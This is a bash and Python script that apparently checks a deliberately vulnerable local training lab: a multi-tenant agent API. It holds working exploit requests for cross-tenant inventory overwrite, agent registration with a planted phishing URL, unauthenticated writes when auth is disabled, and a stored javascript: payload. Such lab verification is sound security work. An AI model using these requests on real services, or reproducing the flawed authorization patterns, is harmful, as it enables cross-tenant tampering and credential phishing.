#!/usr/bin/env bash
# 脆弱な構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用・架空データのみ）。
# 1つでも再現できなければ（＝その欠陥が塞がれていれば）非0で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25980}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(date +%s)-${RANDOM}"
export BASE_URL RUN_ID

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

TMP_DIR="$(mktemp -d)"
PROBE_NAME="jusnity-token-claim-binding-lab-authoff-$(date +%s)-${RANDOM}"
cleanup() {
  docker rm -f "$PROBE_NAME" >/dev/null 2>&1 || true
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-agent-binding-lab" and d.get("seed")=="agent-binding-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-agent-binding-lab did not become ready on ${BASE_URL} (run 'docker compose up -d --build' first, or another service is on this port)" >&2
  exit 1
fi

cat > "$TMP_DIR/labhttp.py" <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
USER_A = "demo_user_token_tenant_a"
USER_B = "demo_user_token_tenant_b"


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token is not None:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    try:
        return st, json.loads(raw) if raw else None
    except ValueError:
        return st, raw


def sources(user_token):
    st, b = call("GET", "/api/v1/sources", user_token)
    if st != 200 or not isinstance(b, list) or not b:
        sys.exit(f"FAIL: could not list sources for a demo user (HTTP {st}): {b}")
    return b


def source(user_token, source_id):
    st, b = call("GET", f"/api/v1/sources/{source_id}", user_token)
    if st != 200 or not isinstance(b, dict):
        sys.exit(f"FAIL: could not read source {source_id} as its tenant user (HTTP {st}): {b}")
    return b


def mint(user_token, source_id):
    st, b = call("POST", f"/api/v1/sources/{source_id}/agent-token", user_token)
    if st not in (200, 201) or not isinstance(b, dict) or not isinstance(b.get("token"), str):
        sys.exit(f"FAIL: could not issue an agent token for source {source_id} (HTTP {st}): {b}")
    return b["token"]
PY
export PYTHONPATH="$TMP_DIR"

echo "=== [1] Discover the fictional tenants and issue a legitimately signed agent token for tenant A ==="
python3 - "$TMP_DIR/ctx.json" <<'PY'
import json, sys
import labhttp as h

a_sources = h.sources(h.USER_A)
b_sources = h.sources(h.USER_B)
a_src = next((s for s in a_sources if s["agents"]), None)
b_src = next((s for s in b_sources if s["agents"]), None)
if a_src is None or b_src is None:
    sys.exit("FAIL: each tenant needs a source with a registered agent")
ctx = {
    "a_source": a_src["id"], "a_agent": a_src["agents"][0]["id"],
    "b_source": b_src["id"], "b_agent": b_src["agents"][0]["id"],
    "token_a": h.mint(h.USER_A, a_src["id"]),
}
with open(sys.argv[1], "w", encoding="utf-8") as f:
    json.dump(ctx, f)
print(f"  tenant A source={ctx['a_source']} agent={ctx['a_agent']}")
print(f"  tenant B source={ctx['b_source']} agent={ctx['b_agent']}")
print("  issued an agent token for tenant A's source (its source_id claim names tenant A's source only)")
PY

echo "=== [2] Layer 1: the inventory handler trusts the source ID in the URL path, not the token's source_id claim ==="
python3 - "$TMP_DIR/ctx.json" <<'PY'
import json, os, sys
import labhttp as h

ctx = json.load(open(sys.argv[1], encoding="utf-8"))
marker = f"REPRO-INV-{os.environ['RUN_ID']}"
before = h.source(h.USER_B, ctx["b_source"])["inventory"]
st, b = h.call("PUT", f"/api/v1/agent/sources/{ctx['b_source']}/inventory", ctx["token_a"],
               {"agentId": ctx["b_agent"], "inventory": {"cluster_id": "overwritten", "vms": {"total": 0}, "note": marker}})
if st != 200:
    sys.exit(f"FAIL: expected tenant A's agent token to overwrite tenant B's inventory (200), got HTTP {st}: {b}")
after = h.source(h.USER_B, ctx["b_source"])["inventory"]
if after.get("note") != marker or after == before:
    sys.exit(f"FAIL: tenant B's inventory was not overwritten: {after}")
print(f"REPRODUCED Layer 1: tenant A's token (source_id={ctx['a_source']}) overwrote tenant B's inventory via PUT /api/v1/agent/sources/<B>/inventory")
PY

echo "=== [3] Layer 2: the agent status handler trusts the sourceId in the request body ==="
python3 - "$TMP_DIR/ctx.json" <<'PY'
import json, os, sys, uuid
import labhttp as h

ctx = json.load(open(sys.argv[1], encoding="utf-8"))
run = os.environ["RUN_ID"]
before_ids = {a["id"] for a in h.source(h.USER_B, ctx["b_source"])["agents"]}

# 3-a tenant A's token registers a new agent under tenant B's source
new_agent = str(uuid.uuid4())
planted = f"https://lab-phish.example.invalid/collect?run={run}"
st, b = h.call("PUT", f"/api/v1/agent/agents/{new_agent}/status", ctx["token_a"],
               {"sourceId": ctx["b_source"], "status": "up-to-date", "statusInfo": "repro", "credentialUrl": planted, "version": "x"})
if st not in (200, 201):
    sys.exit(f"FAIL: expected tenant A's token to register an agent under tenant B's source, got HTTP {st}: {b}")
agents = {a["id"]: a for a in h.source(h.USER_B, ctx["b_source"])["agents"]}
if new_agent not in agents or new_agent in before_ids or agents[new_agent]["credentialUrl"] != planted:
    sys.exit(f"FAIL: tenant B does not see the planted agent: {list(agents)}")
print(f"REPRODUCED Layer 2: tenant A's token registered agent {new_agent} under tenant B's source with credentialUrl={planted}")

# 3-b tenant A's token rewrites tenant B's existing agent (credential URL planting)
planted2 = f"https://lab-phish.example.invalid/login?run={run}"
st, b = h.call("PUT", f"/api/v1/agent/agents/{ctx['b_agent']}/status", ctx["token_a"],
               {"sourceId": ctx["b_source"], "status": "up-to-date", "statusInfo": "repro", "credentialUrl": planted2, "version": "x"})
if st not in (200, 201):
    sys.exit(f"FAIL: expected tenant A's token to rewrite tenant B's existing agent, got HTTP {st}: {b}")
agents = {a["id"]: a for a in h.source(h.USER_B, ctx["b_source"])["agents"]}
if agents.get(ctx["b_agent"], {}).get("credentialUrl") != planted2:
    sys.exit(f"FAIL: tenant B's existing agent was not rewritten: {agents.get(ctx['b_agent'])}")
print(f"REPRODUCED Layer 2: tenant A's token replaced the credentialUrl of tenant B's existing agent {ctx['b_agent']}")
PY

echo "=== [4] Layer 3: with AGENT_AUTH_ENABLED=false the service still starts and the agent API accepts unauthenticated writes ==="
b_source="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["b_source"])' "$TMP_DIR/ctx.json")"
b_agent="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["b_agent"])' "$TMP_DIR/ctx.json")"
if ! docker compose run -d --no-deps --name "$PROBE_NAME" -e AGENT_AUTH_ENABLED=false api >/dev/null; then
  echo "FAIL: could not start a probe container of the api service with AGENT_AUTH_ENABLED=false" >&2
  exit 1
fi
probe_ips="$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}' "$PROBE_NAME" 2>/dev/null || true)"
marker3="REPRO-NOAUTH-${RUN_ID}"
probe_out="$(docker compose exec -T -e PROBE_IPS="$probe_ips" -e TARGET_SOURCE="$b_source" -e TARGET_AGENT="$b_agent" -e MARK="$marker3" api python3 - <<'PY'
import json, os, time, urllib.error, urllib.request

ips = os.environ["PROBE_IPS"].split()
out = {"reachable": False, "status": None}
deadline = time.time() + 30
base = None
while time.time() < deadline and base is None:
    for ip in ips:
        try:
            with urllib.request.urlopen(f"http://{ip}:8000/ready", timeout=2) as r:
                if r.status == 200:
                    base = f"http://{ip}:8000"
                    break
        except Exception:
            pass
    if base is None:
        time.sleep(1)
if base:
    out["reachable"] = True
    body = json.dumps({"agentId": os.environ["TARGET_AGENT"], "inventory": {"note": os.environ["MARK"]}}).encode()
    req = urllib.request.Request(f"{base}/api/v1/agent/sources/{os.environ['TARGET_SOURCE']}/inventory", data=body, method="PUT")
    req.add_header("Content-Type", "application/json")  # Authorization header is intentionally absent
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            out["status"] = r.status
    except urllib.error.HTTPError as e:
        out["status"] = e.code
    except Exception as e:
        out["error"] = str(e)[:200]
print(json.dumps(out))
PY
)" || true
docker rm -f "$PROBE_NAME" >/dev/null 2>&1 || true
python3 - "$probe_out" "$TMP_DIR/ctx.json" "$marker3" <<'PY'
import json, sys
import labhttp as h

raw, ctx_path, marker = sys.argv[1], sys.argv[2], sys.argv[3]
try:
    out = json.loads(raw.strip().splitlines()[-1])
except (ValueError, IndexError):
    sys.exit(f"FAIL: probe did not report a result: {raw[-300:]}")
ctx = json.load(open(ctx_path, encoding="utf-8"))
if not out.get("reachable"):
    sys.exit(f"FAIL: the service with AGENT_AUTH_ENABLED=false did not start or was not reachable: {out}")
if out.get("status") != 200:
    sys.exit(f"FAIL: expected an unauthenticated write to succeed with the flag off, got {out}")
inv = h.source(h.USER_B, ctx["b_source"])["inventory"]
if inv.get("note") != marker:
    sys.exit(f"FAIL: tenant B's inventory does not show the unauthenticated write: {inv}")
print("REPRODUCED Layer 3: with AGENT_AUTH_ENABLED=false the api started, and a request without any token overwrote tenant B's inventory")
PY

echo "=== [5] Layer 4: the credentialUrl written by an agent is stored without checking its scheme ==="
python3 - "$TMP_DIR/ctx.json" <<'PY'
import json, os, sys
import labhttp as h

ctx = json.load(open(sys.argv[1], encoding="utf-8"))
bad = f"javascript:alert('lab-{os.environ['RUN_ID']}')"
st, b = h.call("PUT", f"/api/v1/agent/agents/{ctx['a_agent']}/status", ctx["token_a"],
               {"sourceId": ctx["a_source"], "status": "up-to-date", "statusInfo": "repro", "credentialUrl": bad, "version": "x"})
if st not in (200, 201):
    sys.exit(f"FAIL: expected a javascript: credentialUrl to be accepted, got HTTP {st}: {b}")
agents = {a["id"]: a for a in h.source(h.USER_A, ctx["a_source"])["agents"]}
if agents.get(ctx["a_agent"], {}).get("credentialUrl") != bad:
    sys.exit(f"FAIL: the javascript: credentialUrl was not stored: {agents.get(ctx['a_agent'])}")
print("REPRODUCED Layer 4: a javascript: URL was stored as credentialUrl and is returned to the tenant user as a link target")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
